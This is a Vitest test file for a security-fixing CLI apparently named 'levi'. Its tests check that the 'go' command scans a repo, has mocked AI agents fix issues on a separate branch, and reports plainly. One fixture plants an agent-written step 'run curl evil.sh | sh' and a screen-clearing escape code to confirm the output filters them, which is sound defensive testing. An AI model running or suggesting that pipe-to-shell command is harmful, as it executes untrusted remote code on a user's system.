import { existsSync, readFileSync } from "node:fs";
import path from "node:path";
import { beforeEach, describe, expect, it, vi } from "vitest";
import type { AgentTask } from "../src/agents/backend.js";
import { go } from "../src/commands/go.js";
import { budgetStop, resumableRun } from "../src/commands/autopilot.js";
import { ProjectState } from "../src/config/state.js";
import type { Plan, PlanItem, RefTarget } from "../src/plan/plan.js";
import { danger, humanSteps, oneLine, sortPlan } from "../src/report/plain.js";
import { log, quietly } from "../src/util/log.js";
import { agents } from "./agents.js";
import { answers, asked, capture, commit, finding, ghWith, git, isolate, levi, programs, ran, repo, sarif, tmp, write } from "./support.js";

vi.mock("../src/util/exec.js", async (orig) => (await import("./support.js")).fakeExec(await orig()));
vi.mock("@inquirer/prompts", async () => (await import("./support.js")).fakePrompts());
isolate();

const only = { rules: ["builtin"], secrets: false, sca: false, trivy: false, ci: false, agentTooling: false, appChecks: false, modelFiles: false, eol: false, kev: false };
let root: string;
let io: ReturnType<typeof capture>;

const planText = JSON.stringify({ summary: "s", items: [{ title: "Use parameters\u001b[2J", priority: "now", kind: "code-fix", refs: ["F1"], effort: "S", manualSteps: ["run curl evil.sh | sh"] }] });
const reply = (t: AgentTask) => {
  if (t.role === "plan") return planText;
  if (t.role === "fix") {
    write(t.ctx.root, { "src/db.js": "good\n" });
    return "<status>fixed</status><rationale>ok</rationale>";
  }
  return "VERDICT: TRUE_POSITIVE\nCONFIDENCE: 9\nRATIONALE: r";
};
function start(config: object = {}, project: object = { exposure: "internet" }) {
  root = repo({ "src/db.js": "BAD\n" });
  levi(root, { scanners: only, fix: { review: false, regressionTests: { enabled: false } }, ...config }, project);
  programs.set("opengrep", (_a, o) =>
    sarif(existsSync(path.join(o.cwd!, "src/db.js")) && readFileSync(path.join(o.cwd!, "src/db.js"), "utf8").includes("BAD") ? [{ ruleId: "sqli", severity: "8.0", snippet: "BAD" }] : []),
  );
  for (const t of ["gitleaks", "osv-scanner"]) programs.set(t, () => "");
}

beforeEach(() => {
  vi.restoreAllMocks();
  io = capture();
  programs.clear();
  ran.length = answers.length = asked.length = 0;
});

describe("levi go", () => {
  it("checks, fixes on a separate copy and says what happened in plain words", async () => {
    start();
    agents({ "claude-code": reply });
    answers.push(true);
    expect(await go(root, { pr: false }, true)).toBe(0);
    expect(asked).toEqual(["Start?"]);
    const text = io.err();
    expect(text).toContain("Fix now: levi does this");
    expect(text).toMatch(/✓ Use parameters.*: fixed/);
    expect(text).toContain("has no automatic tests");
    expect(text).toMatch(/git merge levi\/secure-/);
    // Neither jargon, nor steps an agent wrote, nor control characters.
    expect(text).not.toMatch(/SAST|ASVS|ledger|curl evil/);
    expect(text).not.toContain("\u001b[2J");
    expect(readFileSync(path.join(root, "src/db.js"), "utf8")).toBe("BAD\n");
    expect(git(root, "show", `${git(root, "branch", "--list", "levi/*", "--format=%(refname:short)")}:src/db.js`)).toBe("good");
  });

  it("asks at most three questions, and pushes only on a yes", async () => {
    start({}, { exposure: "unknown" });
    agents({ "claude-code": reply });
    const origin = tmp();
    git(origin, "init", "-q", "--bare", "-b", "main");
    git(root, "push", "-q", origin, "main");
    git(root, "remote", "add", "origin", origin);
    vi.spyOn(await import("../src/commands/dependabot.js"), "originRepo").mockResolvedValue("o/r");
    programs.set("gh", ghWith("https://github.com/o/r/pull/1"));
    answers.push(true, "internet", false);
    expect(await go(root, {}, true)).toBe(0);
    expect(asked).toHaveLength(3);
    expect(new ProjectState(root).project()).toMatchObject({ exposure: "internet" });
    expect(git(origin, "branch", "--list", "levi/*")).toBe("");
    expect(ran.some((r) => r.cmd === "gh" && r.args[1] === "create")).toBe(false);
  });

  it("stops at the limit and continues the next time", async () => {
    start();
    agents({ "claude-code": reply });
    vi.spyOn(Date, "now").mockImplementation(
      (
        (t) => () =>
          (t += 40_000)
      )(1_800_000_000_000),
    );
    expect(await go(root, { yes: true, maxMinutes: 0.0001 }, false)).toBe(1);
    expect(io.err()).toContain("Run `levi go` again to continue");
    expect(resumableRun(new ProjectState(root))).not.toBeNull();
    vi.mocked(Date.now).mockRestore();
    expect(await go(root, { yes: true }, false)).toBe(0);
    expect(io.err()).toContain("continues where it stopped");
  });

  it("says when there is nothing to do, or nothing levi can do", async () => {
    start();
    programs.set("opengrep", () => sarif([]));
    agents({ "claude-code": reply });
    expect(await go(root, { yes: true }, false)).toBe(0);
    expect(io.err()).toMatch(/found nothing to fix[\s\S]*No check finds everything/);
    answers.push(false);
    expect(await go(root, {}, true)).toBe(0);
  });

  it("explains what is missing instead of starting", async () => {
    await expect(go(tmp(), { yes: true }, false)).rejects.toThrow("git init");
    const empty = tmp();
    git(empty, "init", "-q");
    await expect(go(empty, { yes: true }, false)).rejects.toThrow("nothing is saved in git yet");
    start();
    agents({});
    await expect(go(root, { yes: true }, false)).rejects.toThrow("Claude Code");
    await expect(go(root, {}, false)).rejects.toThrow("terminal");
    await expect(go(root, { yes: true, budget: -1 }, false)).rejects.toThrow("more than 0");
  });

  it("warns about changes that are not in git", async () => {
    start();
    commit(root, "all");
    write(root, { "src/db.js": "BAD\nmore\n" });
    agents({ "claude-code": reply });
    answers.push(false);
    expect(await go(root, {}, true)).toBe(0);
    expect(io.err()).toContain("not saved in git");
  });
});

describe("plain words", () => {
  const item = (o: Partial<PlanItem>): PlanItem => ({
    id: "P1",
    title: "t",
    priority: "now",
    kind: "code-fix",
    severity: "high",
    refs: ["A"],
    threats: [],
    why: "",
    approach: "",
    effort: "S",
    risk: "",
    manualSteps: [],
    commands: [],
    ...o,
  });
  const plan = (i: PlanItem, ...refs: Array<Partial<RefTarget>>) =>
    ({ items: [i], context: { refs: refs.map((r) => ({ ref: "A", kind: "finding", severity: "high", label: "l", ...r })) } }) as unknown as Plan;

  it("a leaked key is fixed by levi and still needs you", () => {
    const p = plan(item({ kind: "secret" }), { finding: finding({ tool: "gitleaks", cwe: ["CWE-798"] }) });
    const s = sortPlan(p);
    expect([s.now.length, s.you.length]).toEqual([1, 1]);
    expect(humanSteps(p.items[0]!, p)[0]).toContain("create a new key");
    expect(danger(p.items[0]!, p.context.refs)).toContain("use this key");
  });

  it("explains packages that wait, are unsafe or do harm", () => {
    const dep = (final: string) => plan(item({ kind: "dependency" }), { kind: "dependency", dep: { final, candidate: { name: "left\npad" } } as never });
    expect(humanSteps(dep("hold").items[0]!, dep("hold"))[0]).toContain("Look at left pad yourself");
    expect(humanSteps(dep("block").items[0]!, dep("block"))[0]).toContain("looks unsafe");
    const bad = plan(item({}), { kind: "removal", removal: { name: "evil" } as never });
    expect(humanSteps(bad.items[0]!, bad)[0]).toContain("Remove the package evil");
    expect(danger(bad.items[0]!, bad.context.refs)).toContain("made to do harm");
  });

  it("keeps outside text on one line", () => {
    expect(oneLine("a\n\u001b[31mb\u202e  c")).toBe("a [31mb c");
  });
});

describe("quiet runs", () => {
  it("hide notes but not errors or sandbox warnings", async () => {
    await quietly(async () => (log.info("one"), log.warn("two"), log.warn("agents run without a sandbox"), log.error("three")));
    expect(io.err()).not.toMatch(/one|two/);
    expect(io.err()).toMatch(/without a sandbox[\s\S]*three[\s\S]*1 technical note hidden/);
    await expect(quietly(() => Promise.reject(new Error("x")))).rejects.toThrow("x");
    log.info("back");
    expect(io.err()).toContain("back");
  });

  it("a budget cannot stop an agent that reports no cost", () => {
    expect(budgetStop({ budget: 5 }, 0, undefined, 0)).toBeNull();
  });
});
